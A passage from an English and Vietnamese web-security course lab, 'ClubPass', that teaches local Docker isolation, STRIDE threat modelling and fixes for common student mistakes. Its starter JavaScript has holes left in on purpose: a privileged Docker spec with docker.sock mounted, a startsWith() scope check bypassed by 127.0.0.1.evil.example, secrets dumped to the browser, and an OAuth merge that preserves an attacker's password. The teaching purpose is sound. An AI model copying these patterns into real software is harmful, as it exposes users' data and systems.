    <tr><td>6</td><td><strong>TeamVault — Group Project File &amp; Link Sharing Hub</strong></td><td>Assets: private project files, object-storage keys, share-link tokens, user quota. Top threats: presigned upload accepting HTML/SVG or deleting another user's key (<code>[T][E]</code>), SSRF on URL import (<code>[I]</code>), storage exhaustion (<code>[D]</code>).</td></tr>
    <tr><td>7</td><td><strong>Custom topic (your own choice)</strong></td><td>Use your SWP391 project or personal app (must include at least 2 user roles, 1 database, and 1 sensitive flow); document your 4+ assets, 3+ threat actors, trust boundary diagram/table, and 6-row STRIDE plan in <code>docs/milestone-0-threat-model.md</code>.</td></tr>
  </tbody>
</table>

<h4>Deliverables &amp; Milestone 0 completion check</h4>
<div class="callout ok">
  <p><strong>🎯 Done when (Milestone 0):</strong></p>
  <ul>
    <li>Your project repository is initialized with tag/commit <code>milestone-0-foundation</code>, a working <code>.gitignore</code> excluding <code>.env*</code>, and <code>README.md</code> naming your chosen topic and confirming the ethical testing rule (<code>127.0.0.1</code> / owned lab only).</li>
    <li><code>docker-compose.lab.yml</code> (or local lab runner) passes all 6 checks of <code>auditDockerLabSpecSafe</code> (loopback-only ports, no dangerous mounts, no <code>privileged</code>, <code>cap_drop: [ALL]</code>, <code>no-new-privileges</code>, memory/PID limits).</li>
    <li><code>docs/milestone-0-threat-model.md</code> answers all 4 threat-modelling questions with ≥ 4 assets, ≥ 3 threat actors, your initial route attack surface table, and all 6 STRIDE rows mapped to concrete upcoming chapters.</li>
    <li>Your baseline security test suite runs locally with <strong>0 failures</strong>, and you have submitted your registered topic link below before taking <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a>.</li>
  </ul>
</div>
<p>Once Milestone 0 is tagged, complete <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Lesson 0.4 — Chapter 0 Quiz (8 questions)</a> to lock in your reflexes before entering <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Chapter 1 — Injection</a> (and later <a href="/courses/web-security/learn?lessonSlug=sec-1-5-lab">Lab 1.5</a>).</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run <code>node chay/sec-0-3-lab/01-starter-clubpass.mjs</code> and verify every exploit output in sections <code>[1]</code> through <code>[4]</code> appears on your terminal.</li>
    <li>Create <code>chay/sec-0-3-lab/my-fix.mjs</code> from a clean skeleton exporting all 8 functions (<code>auditDockerLabSpecSafe</code>, <code>assertSafeLabTargetSafe</code>, <code>buildPublicConfigSafe</code>, <code>verifyInternalWebhookSafe</code>, <code>mergeOAuthAccountSafe</code>, <code>evaluateThreatModelSafe</code>, <code>createClubPassAppSafe</code>, <code>signClubPassToken</code>) before reading <code>02-loi-giai-clubpass.mjs</code>.</li>
    <li>Run <code>node --test --test-reporter=spec chay/sec-0-3-lab/03-bo-test-cham-diem.mjs</code> against the reference file, then edit line 15 of <code>03-bo-test-cham-diem.mjs</code> to import from <code>'./my-fix.mjs'</code> and fix any failing test until you see <code>pass 10, fail 0</code>.</li>
    <li>Run a controlled regression check inside <code>02-loi-giai-clubpass.mjs</code> (or your <code>my-fix.mjs</code>): temporarily change <code>passwordHash: wasVerified ? existingUser.passwordHash : null,</code> inside <code>mergeOAuthAccountSafe</code> to <code>passwordHash: existingUser.passwordHash,</code> and re-run <code>03-bo-test-cham-diem.mjs</code>. Confirm that Test #5 immediately turns <strong>red</strong> (<code>pass 9, fail 1</code>), then restore the line and confirm all 10 tests return green.</li>
  </ol>
  <p><strong>Done when:</strong> you have reproduced all 4 sections of <code>01-starter-clubpass.mjs</code>, watched Test #5 catch the OAuth pre-account hijacking regression, and finished with <code>tests 10, pass 10, fail 0</code> on <code>03-bo-test-cham-diem.mjs</code>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Loopback binding</span><span class="v">Restricting a local service or Docker port to <code>127.0.0.1</code> / <code>[::1]</code> so only your own machine can connect, blocking LAN and Wi-Fi access.</span></div>
  <div class="kv"><span class="k">Scope guard</span><span class="v">A URL parser check (using <code>new URL()</code>, never <code>startsWith()</code>) that aborts any test script targeting an unauthorized host, protocol, or port.</span></div>
  <div class="kv"><span class="k">Constant-time comparison</span><span class="v">Comparing secret byte buffers with <code>crypto.timingSafeEqual</code> (after checking equal byte length) so response timing never leaks prefix matches.</span></div>
  <div class="kv"><span class="k">Pre-account hijacking</span><span class="v">Registering an unverified password account with a victim's email so the attacker retains access if a later OAuth merge fails to wipe the unverified password.</span></div>
  <div class="kv"><span class="k">STRIDE</span><span class="v">Six-category threat-modelling checklist — Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege.</span></div>
  <div class="kv"><span class="k">IDOR (Insecure Direct Object Reference)</span><span class="v">Reading or modifying another user's record simply by changing an object ID when the server forgets to verify ownership.</span></div>
  <div class="kv"><span class="k">Trust boundary</span><span class="v">Any line where data crosses from an untrusted zone (browser, mobile app, external webhook) into a trusted zone (your API or database).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Before chasing advanced exploits, lock down the four Phase 0 basics: an isolated local lab, zero secret leaks, a living 20-minute STRIDE threat model, and server-side identity/ownership enforcement.</li>
  <li>Always bind vulnerable Docker labs strictly to <code>127.0.0.1</code> with dropped Linux capabilities, <code>no-new-privileges</code>, and memory/PID caps, and validate test target URLs with <code>new URL()</code> rather than <code>startsWith()</code>.</li>
  <li>Build public browser configs, request bodies, and Docker mount rules from explicit allowlists, compare internal secrets with <code>crypto.timingSafeEqual</code> (checking byte length first), and only auto-merge OAuth accounts when the IdP confirms <code>emailVerified</code> and the normalized email matches (wiping <code>passwordHash</code> on unverified accounts).</li>
  <li>Turn STRIDE findings into concrete runtime controls (HMAC-signed sessions, owner/role checks, field allowlists, structured audit logs, per-actor rate limits) backed by automated regression tests.</li>
  <li>Registering your course-long topic and committing <strong>Milestone 0</strong> gives you a real repository and threat model to harden across Chapters 1 through 11.</li>
  <li>Next step: test your Chapter 0 instincts in <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a>, then dive into <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Chapter 1 — SQL Injection</a>.</li>
</ul>

<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 Project (Official)</span><span class="lc-sub">Official hub for OWASP Top 10:2025 and 2021 categories so you can map every threat in your Milestone 0 model accurately.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Docker_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">OWASP Docker Security Cheat Sheet</span><span class="lc-sub">Official hardening checklist for loopback ports, dropping Linux capabilities, no-new-privileges, and avoiding dangerous host mounts.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🗺️</span>
  <span class="lc-body"><span class="lc-title">OWASP Threat Modeling Cheat Sheet</span><span class="lc-sub">Practical reference for assets, trust boundaries, STRIDE, and turning threat-model findings into testable engineering controls.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-juice-shop/" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">OWASP Juice Shop (Official Vulnerable Lab)</span><span class="lc-sub">The flagship Node.js/Express vulnerable web app you run locally in Docker on 127.0.0.1 throughout this course.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">
  <span class="lc-ico">📝</span>
  <span class="lc-body"><span class="lc-title">Next: Lesson 0.4 — Chapter 0 Quiz (8 questions)</span><span class="lc-sub">Check your Phase 0 security reflexes on 8 realistic code, Docker config, and threat-modelling scenarios before starting Chapter 1.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bài 0.3 · Lab &amp; Mốc dự án 0</span>
<h2>Soi phòng lab hở, vá những lỗi nền tảng sinh viên hay mắc và chốt bản mô hình hoá mối đe doạ 20 phút đầu tiên</h2>
<p class="lead">Qua 4 bài của Mục 0 — <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Bắt đầu tại đây (2/2)</a>, <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a> và <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Bài 0.2</a> — bạn đã dựng xong bộ khung tư duy bảo mật web: bộ ba CIA &amp; OWASP Top 10, các vụ lộ lọt thật và sai lầm phổ biến của sinh viên, phòng lab Docker cô lập, cùng mô hình hoá mối đe doạ STRIDE trong 20 phút. Giờ là lúc ghép cả 4 mảnh đó vào MỘT buổi thực hành trọn vẹn: bạn sẽ kiểm tra ứng dụng thử cục bộ cố ý có lỗ hổng (<strong>ClubPass</strong>), tự tay tái hiện từng lỗi trên máy, vá sạch cả 4 lớp, tự chấm bằng bộ test 10 điểm và chính thức khởi động <strong>Mốc dự án 0</strong> cho đề tài xuyên suốt của mình.</p>

<div class="callout warn"><strong>Ranh giới đạo đức &amp; phạm vi OWASP:</strong> mọi màn demo và kiểm thử trong bài lab này chỉ chạy hoàn toàn bên trong tiến trình Node.js cục bộ trên máy bạn bằng đối tượng <code>Request</code>/<code>Response</code> chuẩn web nhắm tới <code>127.0.0.1</code> — tuyệt đối không thử lên bất kỳ trang web thật hay máy chủ trường nào, đúng theo luật chơi ở <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a>. Bài lab tổng hợp trực tiếp <strong>A01:2025 Broken Access Control (Phân quyền hỏng)</strong> (cũng là <strong>A01:2021</strong>), <strong>A02:2025 Security Misconfiguration (Cấu hình bảo mật sai)</strong> (trước là <strong>A05:2021</strong>), <strong>A06:2025 Insecure Design (Thiết kế thiếu an toàn)</strong> (trước là <strong>A04:2021</strong>), <strong>A07:2025 Authentication Failures (Lỗi xác thực)</strong> (cũng là <strong>A07:2021</strong>) và <strong>A09:2025 Security Logging and Alerting Failures (Lỗi ghi nhật ký và cảnh báo bảo mật)</strong> (cũng là <strong>A09:2021</strong>).</div>

<h3>Bối cảnh &amp; phiếu việc thật: rà soát ClubPass trước ngày hội Câu lạc bộ ở trường</h3>
<p>Hãy hình dung tình huống rất quen thuộc ở đồ án SWP391 hoặc lúc mới vào thực tập OJT: còn hai tuần nữa tới ngày hội mở cửa Câu lạc bộ (Campus Open Day), một nhóm sinh viên vừa viết xong <strong>ClubPass</strong> — dịch vụ API nhỏ dùng để cấp vé sự kiện kèm mã QR bí mật, cho ban tổ chức (<code>staff</code>) quét check-in ở cổng, đồng bộ trạng thái thanh toán qua webhook nội bộ (internal webhook — tín hiệu máy chủ gọi máy chủ) và hỗ trợ đăng nhập Google OAuth. Trước khi nhóm đẩy lên VPS, tech lead giao cho bạn một phiếu <strong>rà soát sẵn sàng bảo mật Giai đoạn 0 (Phase 0 Security Readiness Review)</strong> vì 4 lỗi nền tảng đang lộ ngay trên bề mặt.</p>
<p>Cứ tưởng tượng ClubPass giống việc dựng cổng soát vé cho đêm nhạc ở sân trường trước giờ mở cửa. Bốn khâu chuẩn bị cơ bản cùng hỏng một lượt: (1) khu diễn tập lại dựng ngay ngoài đường lớn kèm chùm chìa khoá tổng treo trên hàng rào thay vì rào kín hậu trường (cấu hình Docker lab hở + chốt kiểm phạm vi URL bị lừa); (2) quầy vé in luôn mật mã két sắt lên mặt sau tờ rơi phát cho khách, và vẫn để nguyên ổ khoá phụ của kẻ lạ trên tủ đồ thành viên sau khi chủ thật đã xuất trình giấy tờ (lộ bí mật ra trình duyệt, so khoá bằng <code>===</code> và lỗi chiếm tài khoản trước khi gộp OAuth); (3) người kiểm bản vẽ an toàn đóng dấu "ĐẠT" mà không soi nổi một cánh cửa nào (bộ kiểm STRIDE làm cho có); và (4) bảo vệ cổng thấy ai đeo bảng giấy tự viết chữ "STAFF" cũng cho vào xem trộm vé QR của sinh viên khác rồi tự ghi thêm điểm VIP lên vé (IDOR, Giả mạo, Sửa dữ liệu, Leo thang đặc quyền, không ghi nhật ký và không giới hạn tần suất).</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-3-lab-a1.webp" alt="Minh hoạ bốn cổng nền tảng bảo mật của Chương 0: vòm phòng lab cách ly trên vòng lặp cục bộ, két sắt giữ khoá bí mật tách khỏi cấu hình công khai, tấm khiên sáu cạnh STRIDE bao quanh bản vẽ thiết kế, và trạm soát vé ký mật mã trước khi mở cửa API."></p>
<p><em>Hình trên:</em> bốn cánh cổng nền tảng bảo mật bạn sẽ tự tay kiểm tra và tăng cứng trong bài lab này — vòm phòng lab cách ly trên vòng lặp cục bộ (loopback), két sắt giữ bí mật phía máy chủ tách bạch với cấu hình công khai gửi xuống trình duyệt, bộ kiểm thiết kế STRIDE tự động, và trạm soát vé ký mật mã chặn giả mạo, IDOR, gán thừa trường dữ liệu và gửi request ồ ạt.</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Phòng lab an toàn &amp; chốt phạm vi (<a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a>)</div><div class="lz-nsub">Cấu hình Docker của ClubPass mở cổng <code>3000:3000</code> ra <code>0.0.0.0</code>, gắn <code>/var/run/docker.sock</code>, chạy <code>privileged: true</code> và kiểm URL mục tiêu bằng <code>startsWith('http://127.0.0.1')</code> — dễ dàng bị lừa bởi <code>http://127.0.0.1.evil.example</code> và cổng <code>22</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Sai lầm sinh viên hay mắc (<a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Bắt đầu 2/2</a>)</div><div class="lz-nsub"><code>buildPublicConfigUnsafe</code> rải toàn bộ biến môi trường máy chủ ra trình duyệt; <code>verifyInternalWebhookUnsafe</code> so token bằng <code>===</code>; <code>mergeOAuthAccountUnsafe</code> bật <code>emailVerified: true</code> nhưng vẫn giữ nguyên mật khẩu kẻ xấu đặt sẵn.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Kiểm tự động mô hình STRIDE (<a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Bài 0.2</a>)</div><div class="lz-nsub"><code>evaluateThreatModelUnsafe</code> luôn trả về mảng rỗng <code>[]</code>, che giấu 8 chốt chặn STRIDE nền tảng bị thiếu trên <code>GET /api/passes/:id</code> và <code>POST /api/passes/:id/checkin</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Tăng cứng ClubPass lúc chạy (<a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu 1/2</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Bài 0.2</a>)</div><div class="lz-nsub"><code>handleClubPassUnsafe</code> tin thẳng header <code>x-user-id</code>/<code>x-user-role</code> do client gửi, để lộ mã QR của sinh viên khác qua IDOR, cho sinh viên giả danh <code>staff</code> check-in kèm trường lạ (<code>vipBonus</code>, <code>role</code>), không ghi audit log (nhật ký kiểm toán) và không giới hạn tần suất (rate limit).</div></div></div>
</div>

<h3>Yêu cầu bài lab (làm theo thứ tự)</h3>
<p>Toàn bộ script trong bài lab này chỉ dùng module có sẵn của Node.js (<code>node:crypto</code>, <code>node:test</code>, <code>node:assert/strict</code> và <code>Request</code>/<code>Response</code> chuẩn web), không cần chạy <code>npm install</code>. Bạn chạy giống hệt nhau trên macOS, Linux và Windows PowerShell với <strong>Node.js 22+</strong> (đã kiểm chứng trên Node v26.8.1).</p>
<ol>
  <li><strong>Tái hiện đủ 4 nhóm lỗi tại máy:</strong> chạy <code>node chay/sec-0-3-lab/01-starter-clubpass.mjs</code> và xác nhận bạn thấy rõ: tên miền giả mạo lọt chốt phạm vi, lộ <code>PAYMENT_API_SECRET</code>, mật khẩu kẻ xấu vẫn sống sau khi gộp OAuth, bộ kiểm STRIDE báo <code>0</code> sai sự thật, lộ mã QR <code>QR-BINH-4409</code> qua IDOR và giả danh <code>staff</code> chèn <code>vipBonus: 9999</code>.</li>
  <li><strong>Viết bộ kiểm phòng lab Docker &amp; chốt phạm vi URL (Bài 0.1):</strong> viết <code>auditDockerLabSpecSafe(spec)</code> kiểm đủ 6 luật cách ly (<code>LOOPBACK_ONLY</code>, <code>NO_DANGEROUS_MOUNTS</code> theo cơ chế <strong>danh sách trắng — allowlist</strong>: chỉ cho phép named volume hoặc bind-mount nằm trong <code>projectDir</code> sau khi dùng <code>path.resolve</code> kèm kiểm tiền tố có dấu phân cách <code>path.sep</code>, tuyệt đối không dùng danh sách đen ngắn ngủi, <code>NO_PRIVILEGED</code>, <code>DROP_CAPABILITIES</code>, <code>NO_NEW_PRIVILEGES</code>, <code>RESOURCE_LIMITS</code>) và <code>assertSafeLabTargetSafe(urlString)</code> phân tích bằng <code>new URL()</code> chỉ cho phép <code>http:</code>/<code>https:</code>, địa chỉ vòng lặp nội bộ (<code>127.0.0.1</code>, <code>localhost</code>, <code>[::1]</code>) và cổng lab hợp lệ (<code>3000</code>, <code>8080</code> hoặc <code>18500–18599</code>).</li>
  <li><strong>Vá 3 lỗi sinh viên hay mắc (Bắt đầu 2/2):</strong> viết <code>buildPublicConfigSafe(env)</code> dùng danh sách trắng (allowlist) rõ ràng (<code>appName</code>, <code>campusCode</code>, <code>supportEmail</code>); <code>verifyInternalWebhookSafe(received, expected)</code> kiểm kiểu chuỗi + kiểm độ dài byte + <code>crypto.timingSafeEqual</code> (so khớp thời gian hằng duyệt trọn mọi byte để thời gian chạy không làm lộ độ dài tiền tố trùng khớp cho tấn công đo thời gian; nói thẳng rằng với chuỗi ngắn qua mạng nhiễu thì rất khó khai thác thực tế, nhưng đây chỉ tốn một dòng mã và là thói quen bắt buộc mỗi khi so bí mật); và <code>mergeOAuthAccountSafe(existingUser, oauthProfile)</code> từ chối gộp nếu nhà cung cấp OAuth chưa xác minh email (<code>oauthProfile.emailVerified !== true</code> → ném <code>OAUTH_EMAIL_NOT_VERIFIED</code>) hoặc email sau khi chuẩn hoá không khớp <code>existingUser.email</code> (ném <code>OAUTH_EMAIL_MISMATCH</code>), rồi mới đặt <code>passwordHash: null</code> khi gộp vào tài khoản <em>chưa xác thực email</em> (còn tài khoản đã xác thực thì giữ nguyên <code>passwordHash</code>).</li>
  <li><strong>Viết bộ kiểm STRIDE tự động (Bài 0.2):</strong> viết <code>evaluateThreatModelSafe(model)</code> soi từng tuyến đường (route) theo đủ 6 chữ: <code>S</code> (<code>signed_session</code>), <code>T</code> (<code>input_allowlist</code> khi <code>acceptsBody</code>), <code>R</code> (<code>audit_log</code> khi <code>sensitiveAction</code>), <code>I</code> (<code>owner_check</code> khi <code>returnsPrivateData</code>), <code>D</code> (<code>rate_limit</code>) và <code>E</code> (<code>server_role_check</code> khi <code>adminOnly</code>).</li>
  <li><strong>Tăng cứng ClubPass lúc chạy (Bắt đầu 1/2 &amp; Bài 0.2):</strong> viết <code>signClubPassToken(secret, userId, role)</code> và <code>createClubPassAppSafe({ secret, maxRequestsPerActor })</code> buộc xác minh Bearer token ký HMAC-SHA256 (bỏ qua <code>x-user-id</code>/<code>x-user-role</code>), giới hạn tần suất tầng đã xác thực theo đúng <code>actor.userId</code> (trả <code>429</code> kể cả khi kẻ gửi đổi <code>x-client-ip</code> liên tục — lưu ý ở môi trường thật cần thêm tầng giới hạn theo IP từ reverse proxy tin cậy cho request chưa xác thực), kiểm quyền chủ sở hữu hoặc <code>staff</code> ở <code>GET /api/passes/:id</code> (trả <code>403</code> nếu IDOR), và ở <code>POST /api/passes/:id/checkin</code> kiểm vai trò <code>staff</code> + chỉ cho phép đúng trường <code>{ gate }</code> + ghi nhật ký kiểm toán có cấu trúc.</li>
  <li><strong>Xuất đủ 8 hàm và chứng minh bằng bộ test 10 điểm:</strong> vì <code>01-starter-clubpass.mjs</code> chỉ là tệp chạy minh hoạ lỗi (chưa <code>export</code> hàm nào), hãy tạo tệp <code>chay/sec-0-3-lab/my-fix.mjs</code> sạch và <code>export</code> đúng 8 hàm bộ chấm cần:
    <code>auditDockerLabSpecSafe</code>, <code>assertSafeLabTargetSafe</code>, <code>buildPublicConfigSafe</code>, <code>verifyInternalWebhookSafe</code>, <code>mergeOAuthAccountSafe</code>, <code>evaluateThreatModelSafe</code>, <code>createClubPassAppSafe</code> và <code>signClubPassToken</code>.
    Đổi dòng 15 trong <code>03-bo-test-cham-diem.mjs</code> thành <code>} from './my-fix.mjs';</code> rồi chạy kiểm thử đạt <strong>10/10 xanh</strong>.</li>
</ol>

<h4>Bản đồ nhanh: Lỗi trong mã khởi đầu → Hàm vá cần viết → Test #n</h4>
<p>Lần đầu chạm một bài tổng hợp có tới 6 luật Docker và đủ 6 chữ STRIDE rất dễ bị ngợp. Hãy dùng bảng ánh xạ 1-1 này để nhìn phát thấy ngay mỗi lỗi trong <code>01-starter-clubpass.mjs</code> đi với hàm nào và bài test nào trong bộ chấm:</p>
<table>
  <thead>
    <tr><th>Lỗi trong mã khởi đầu (<code>01-starter-clubpass.mjs</code>)</th><th>Hàm vá &amp; luật cần cài</th><th>Test chấm</th></tr>
  </thead>
  <tbody>
    <tr><td><code>unsafeDockerSpec</code>: cổng <code>3000:3000</code> hở, mount <code>docker.sock</code>, <code>privileged: true</code>, thiếu <code>capDrop</code>, <code>noNewPrivileges: false</code>, thiếu giới hạn RAM/PID</td><td><code>auditDockerLabSpecSafe(spec)</code> — 6 luật Docker + danh sách trắng mount (<code>projectDir</code> hoặc named volume)</td><td><strong>Test #1</strong></td></tr>
    <tr><td><code>isAllowedTargetUnsafe</code>: <code>startsWith()</code> cho qua <code>127.0.0.1.evil.example</code> và cổng SSH <code>22</code></td><td><code>assertSafeLabTargetSafe(urlString)</code> — phân tích <code>new URL()</code> kiểm giao thức, host loopback &amp; cổng lab</td><td><strong>Test #2</strong></td></tr>
    <tr><td><code>buildPublicConfigUnsafe</code>: <code>{ ...env }</code> đẩy <code>PAYMENT_API_SECRET</code> &amp; <code>DATABASE_URL</code> ra trình duyệt</td><td><code>buildPublicConfigSafe(env)</code> — danh sách trắng đúng 3 trường công khai</td><td><strong>Test #3</strong></td></tr>
    <tr><td><code>verifyInternalWebhookUnsafe</code>: <code>===</code> dừng sớm ở byte lệch đầu tiên và không kiểm kiểu dữ liệu</td><td><code>verifyInternalWebhookSafe(received, expected)</code> — kiểm kiểu + độ dài byte + <code>crypto.timingSafeEqual</code></td><td><strong>Test #4</strong></td></tr>
    <tr><td><code>mergeOAuthAccountUnsafe</code>: bật <code>emailVerified: true</code> vô điều kiện (không kiểm xác minh/khớp email từ IdP) và giữ nguyên <code>passwordHash</code> kẻ xấu</td><td><code>mergeOAuthAccountSafe(existingUser, oauthProfile)</code> — kiểm IdP đã xác minh + khớp email chuẩn hoá, xoá <code>passwordHash</code> nếu chưa xác thực</td><td><strong>Test #5</strong></td></tr>
    <tr><td><code>evaluateThreatModelUnsafe</code>: luôn trả <code>[]</code>, che giấu 8 chốt chặn thiếu trên đủ 6 chữ STRIDE (<code>S–T–R–I–D–E</code>)</td><td><code>evaluateThreatModelSafe(model)</code> — báo đủ thiếu sót từng tuyến và về <code>0</code> khi đủ chốt chặn</td><td><strong>Test #6, #7</strong></td></tr>
    <tr><td><code>handleClubPassUnsafe</code> <code>[S][I]</code>: tin header <code>x-user-id</code>/<code>x-user-role</code>; thiếu kiểm chủ sở hữu ở <code>GET /api/passes/:id</code></td><td><code>signClubPassToken</code> + <code>createClubPassAppSafe</code> — xác thực Bearer HMAC (<code>401</code>) + kiểm chủ sở hữu/<code>staff</code> (<code>403</code>)</td><td><strong>Test #8</strong></td></tr>
    <tr><td><code>handleClubPassUnsafe</code> <code>[E][T][R]</code>: thiếu kiểm <code>staff</code>, rải mọi trường body (<code>vipBonus</code>, <code>role</code>), thiếu audit log</td><td><code>createClubPassAppSafe</code> — kiểm <code>staff</code> phía máy chủ (<code>403</code>), danh sách trắng <code>{ gate }</code> (<code>400</code>), ghi <code>auditLogs</code></td><td><strong>Test #9</strong></td></tr>
    <tr><td><code>handleClubPassUnsafe</code> <code>[D]</code>: không có rate limit (và tin <code>x-client-ip</code> rất dễ bị giả mạo)</td><td><code>createClubPassAppSafe</code> — giới hạn tầng đã xác thực theo <code>actor.userId</code> (<code>429</code>)</td><td><strong>Test #10</strong></td></tr>
  </tbody>
</table>

<h3>Mã khởi đầu — chạy thật để thấy cả 4 nhóm lỗi nền tảng</h3>
<p>Lưu đoạn mã dưới đây thành <code>chay/sec-0-3-lab/01-starter-clubpass.mjs</code> và chạy lệnh <code>node chay/sec-0-3-lab/01-starter-clubpass.mjs</code>. Để ý rằng script không hề mở cổng mạng hay gọi máy chủ ngoài — mọi request chạy ngay trong tiến trình Node.js bằng <code>Request</code>/<code>Response</code> chuẩn web.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành 01-starter-clubpass.mjs và chạy: node 01-starter-clubpass.mjs</span>
<span class="tok-comment">// Ứng dụng khởi đầu Lab 0: "ClubPass" — cố ý có lỗi để kiểm tra cục bộ (CHỈ CHẠY TẠI MÁY).</span>
<span class="tok-comment">// Tổng hợp đủ 4 bài Chương 0: 0.1 (Lab an toàn), 0.9 (Lỗi sinh viên), 0.2 (STRIDE), 0.8 (IDOR/Auth).</span>

<span class="tok-comment">// --- PHẦN 1 (Bài 0.1): Cấu hình Docker yếu &amp; chốt phạm vi startsWith() bị lừa ---</span>
const unsafeDockerSpec = {
  image: 'bkimminich/juice-shop',
  ports: ['3000:3000'], <span class="tok-comment">// LỖI: mở trên 0.0.0.0 (phơi ra mạng LAN/Wi-Fi)</span>
  volumes: ['/var/run/docker.sock:/var/run/docker.sock'], <span class="tok-comment">// LỖI: trao toàn quyền Docker máy thật</span>
  privileged: true, <span class="tok-comment">// LỖI: tắt lớp cách ly container của Linux</span>
  capDrop: [], <span class="tok-comment">// LỖI: giữ nguyên các quyền nhân Linux mặc định</span>
  noNewPrivileges: false, <span class="tok-comment">// LỖI: cho phép leo thang đặc quyền trong container</span>
  memoryLimit: null, <span class="tok-comment">// LỖI: không giới hạn RAM</span>
  pidsLimit: null, <span class="tok-comment">// LỖI: không giới hạn số tiến trình</span>
};

function isAllowedTargetUnsafe(urlString) {
  <span class="tok-comment">// LỖI: kiểm tiền tố chuỗi bị lừa bởi http://127.0.0.1.evil.example/api</span>
  return urlString.startsWith('http://127.0.0.1') || urlString.startsWith('http://localhost');
}

<span class="tok-comment">// --- PHẦN 2 (Bài 0.9): Lộ bí mật, so bằng ===, gộp OAuth giữ mật khẩu kẻ xấu ---</span>
const serverEnv = {
  APP_NAME: 'ClubPass Campus',
  CAMPUS_CODE: 'FPTU-HCM',
  SUPPORT_EMAIL: 'clubpass@example.edu',
  PAYMENT_API_SECRET: 'sk_live_clubpass_99281a',
  INTERNAL_SYNC_TOKEN: 'sync_tok_fptu_77412b',
  DATABASE_URL: 'postgres://app:super_secret@127.0.0.1:5432/clubpass',
};

function buildPublicConfigUnsafe(env) {
  <span class="tok-comment">// LỖI: rải nguyên toàn bộ biến môi trường máy chủ gửi xuống trình duyệt</span>
  return { ...env };
}

function verifyInternalWebhookUnsafe(received, expected) {
  <span class="tok-comment">// LỖI: === dừng sớm ở byte lệch đầu tiên (lộ thời gian) và không kiểm kiểu dữ liệu</span>
  return received === expected;
}

function mergeOAuthAccountUnsafe(existingUser, oauthProfile) {
  <span class="tok-comment">// LỖI: không kiểm oauthProfile.emailVerified/khớp email VÀ giữ nguyên passwordHash kẻ xấu lập trước</span>
  return {
    ...existingUser,
    oauthProvider: oauthProfile.provider,
    oauthSub: oauthProfile.sub,
    emailVerified: true,
  };
}

<span class="tok-comment">// --- PHẦN 3 (Bài 0.2): Bộ kiểm mô hình đe doạ STRIDE làm cho có ---</span>
const clubPassThreatModel = {
  appName: 'ClubPass (Student Club Check-in API)',
  trustBoundary: 'Browser / Mobile Client -&gt; ClubPass API',
  routes: [
    {
      route: 'GET /api/passes/:id',
      acceptsBody: false,
      sensitiveAction: false,
      returnsPrivateData: true,
      adminOnly: false,
      controls: [], <span class="tok-comment">// Thiếu: signed_session, owner_check, rate_limit</span>
    },
    {
      route: 'POST /api/passes/:id/checkin',
      acceptsBody: true,
      sensitiveAction: true,
      returnsPrivateData: false,
      adminOnly: true,
      controls: [], <span class="tok-comment">// Thiếu: signed_session, input_allowlist, audit_log, rate_limit, server_role_check</span>
    },
  ],
};

function evaluateThreatModelUnsafe(_model) {
  <span class="tok-comment">// LỖI: đóng dấu "không có mối đe doạ" mà không kiểm gì cả</span>
  return [];
}

<span class="tok-comment">// --- PHẦN 4 (Bài 0.8 &amp; 0.2): Bộ xử lý HTTP ClubPass chưa tăng cứng ---</span>
const passes = new Map([
  ['P-101', { id: 'P-101', ownerId: 'sv-an', event: 'AI Hackathon', status: 'ISSUED', secretQr: 'QR-AN-8821' }],
  ['P-102', { id: 'P-102', ownerId: 'sv-binh', event: 'Cyber CTF', status: 'ISSUED', secretQr: 'QR-BINH-4409' }],
]);

async function handleClubPassUnsafe(request) {
  const url = new URL(request.url);
  <span class="tok-comment">// LỖI [S][E]: tin thẳng header do client tự điền, không xác minh mật mã</span>
